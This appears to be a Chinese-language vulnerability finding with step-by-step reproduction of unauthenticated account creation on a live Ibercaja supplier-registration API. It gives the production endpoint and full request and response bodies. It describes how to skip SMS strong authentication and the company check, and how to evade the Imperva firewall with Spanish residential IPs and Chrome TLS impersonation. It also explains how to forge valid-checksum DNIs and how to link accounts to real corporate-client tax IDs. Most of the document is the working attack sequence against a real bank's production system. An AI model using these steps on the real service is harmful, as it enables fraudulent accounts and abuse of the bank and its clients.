# Ibercaja ebe confirming 供应商注册 /registro-completo 未授权建号（免短信 SCA、免公司校验）

> 2026-11-09 首次验证（finding_id=501/502），2026-11-10 现网复测仍成立（finding_id=882）。
> 2026-11-10 复测新增关键判据：`result:"success"` 单独出现是**假阳性**，必须以 `validado:true` + registro-usuario 状态翻转双判据确认。

## 结论
`POST https://ebe.ibercaja.es/soporte/gestion-cliente/representacion-empresa/v1/api/confirming-proveedores/registro-completo`
零 Cookie / 零 Token 可直接调用并真实创建 confirming 用户：前端要求的第 1 步公司校验（registro-empresa）与短信 SCA（`/api/confirming/validacion/iniciacion|reintento|finalizacion`）在服务端均无会话/步骤绑定，可整体跳过。
账号形态：登录名 = DNI 前 8 位（去校验字母），口令策略仅 `/^\d{6}$/`。

## 前置
- **出口**：西班牙住宅 IP（region-ES）。前置 Imperva/Incapsula 对机房/境外 IP 直接 B16。2026-11-10 复测走的是平台 Imperva 放行信道（如 `127.0.0.1:21104`，出口 190.4.117.63）。
- **客户端**：`curl_cffi` impersonate="chrome"（或 curl 带完整 Chrome 头）。裸 requests/urllib 常被 TLS 指纹挡。
- **输入**：校验位合法的合成 DNI（`letters[int(dni[:8])%23]`，letters=`TRWAGMYFPDXBNJZSQVHLCKE`）、6 位数字 clave、**格式合法且可投递**的自控邮箱 + 西班牙 6xx/7xx 手机、任意真实对公客户 NIF。
- `Content-Type: application/json`，字段一个都不能少。

## 复现
### 0) 基线（同一 DNI 建号前）
```
POST .../api/confirming-proveedores/registro-usuario
{"dni":"<合成DNI>","nombre":"Probe","apellidos":"Qa Test","genero":"Masculino",
 "email":"<自控邮箱>","verificacionEmail":"<自控邮箱>","telefono":"<6xx/7xx 手机>"}
→ 200 {"status":0,"message":null,"response":{"valid":false,"resultTitle":"","resultSubtitle":"","result":"success"}}
```
注意：这里 `result` 同样是 `success`。所以 `result` 字段在任何情况下都没有判别力。

### 1) 建号（无任何凭据）
```
POST .../api/confirming-proveedores/registro-completo
{"usuario":"<DNI前8位>","clave":"<6位数字>",
 "datosUsuario":{"dni":"<合成DNI>","nombre":"Probe","apellidos":"Qa Test","genero":"Masculino",
   "email":"<自控邮箱>","verificacionEmail":"<自控邮箱>","telefono":"<6xx/7xx 手机>"},
 "datosEmpresa":{"nifVatID":"<真实对公客户NIF>","refProveedor":"48-000001-01","refFactura":"0000000001.0",
   "fechaVencimientoFactura":"2027-06-30","importeFactura":"100.00"}}
→ 200 {"idCliente":null,"idEmpresa":null,"idRelacion":null,"status":0,"message":null,
       "response":{"validado":true,"resultTitle":null,"resultSubtitle":null,"result":"success"}}
```
本步刻意不带 Cookie、不先调 `/api/confirming/validacion/*`、不先走 `registro-empresa` —— 这就是「越步」的证明方式。
`idCliente/idEmpresa/idRelacion` 全为 null 是正常返回形态，不是失败信号。

### 2) 状态翻转（证明落库）
同一 DNI 复投 registro-usuario：
```
→ 200 {"status":0,
       "message":"El usuario <合成DNI> ya es cliente del servicio de confirming de no clientes.",
       "response":{"valid":false,
                   "resultTitle":"Ya eres usuario del servicio de confirming de no clientes",
                   "resultSubtitle":"Usuario ya existente, para agregar una nueva empresa debes acceder con tus credenciales a la web y seleccionar “AÑADIR EMPRESA”",
                   "result":"warning"}}
```
建号前 `valid:false/result:success`（无记录）→ 建号后 `message` 明示已是用户 + `result:warning`（已存在）。**状态翻转即写入证据。**

## 判据（核心，务必按此顺序判断）
1. 第 1 步 `response.validado == true` **且** `message == null`；
2. 第 2 步 `message` 含 `ya es cliente del servicio de confirming de no clientes`、`result == "warning"`。
两条同时成立才算建号成功。

**单看 `result:"success"` 会误判**：服务端在联系方式不合法 / 未落库时也返回 `result:"success"`，只是 `validado:false`，且随后 registro-usuario 状态不翻转。

## 阴性对照（用来区分真假 success，报告里必须展示）
把 email 换成不可投递域、telefono 换成不合规号段后再打 registro-completo：
```
→ 200 {"validado":false,"result":"success"}
复投 registro-usuario → 200 {"valid":false,"result":"success"}     # 仍是「无此用户」，即未落库
```
结论：`result` 是恒 `success` 的装饰字段，真正的写入标志是 `validado`。联系方式（邮箱域可投递性 / 手机号段）是服务端**隐性校验**项，不是随便填即可。

## 越步细节
- 前端正常流程在 registro-completo 之前会调 `/api/confirming/validacion/iniciacion|reintento|finalizacion` 做短信 SCA；服务端不校验会话或步骤顺序，跳过短信直接建号成功。
- SCA 通道本身也是匿名的且与建号无关联：
  ```
  POST .../api/confirming/validacion/iniciacion {"numTelefono":"<6xx/7xx 手机>"}   # 零 Cookie
  → 200 {"idProcesoSca":"<uuid>","estado":0}
  ```
  可为任意号码开流程，说明服务端没有「会话—步骤—SCA」绑定（该接口族另见 KB 876）。
- 真实对公客户 NIF 在 `registro-empresa` 会回 `validado:true` +「La empresa ya es cliente de Ibercaja」+ `result:"warning"`，但该端点只给前端告警，registro-completo 不做拦截。
- DTO：`usuario` 为字符串（=DNI 去校验字母）；`clave` 前端仅校验 `/^\d{6}$/`；匿名 SettingsJs 返回 `identidadUri=https://banca.ibercaja.es`。

## 未验证边界
仅证明「匿名建号 + 账号真实落库 + 可挂靠任意真实企业 NIF」。账号能否在 banca.ibercaja.es / identidad 登录建立会话未验证（`/Account%5CLogin` 返回 404，SPA 入口未定位）；亦未证明可读取该企业发票或付款数据。定级 high。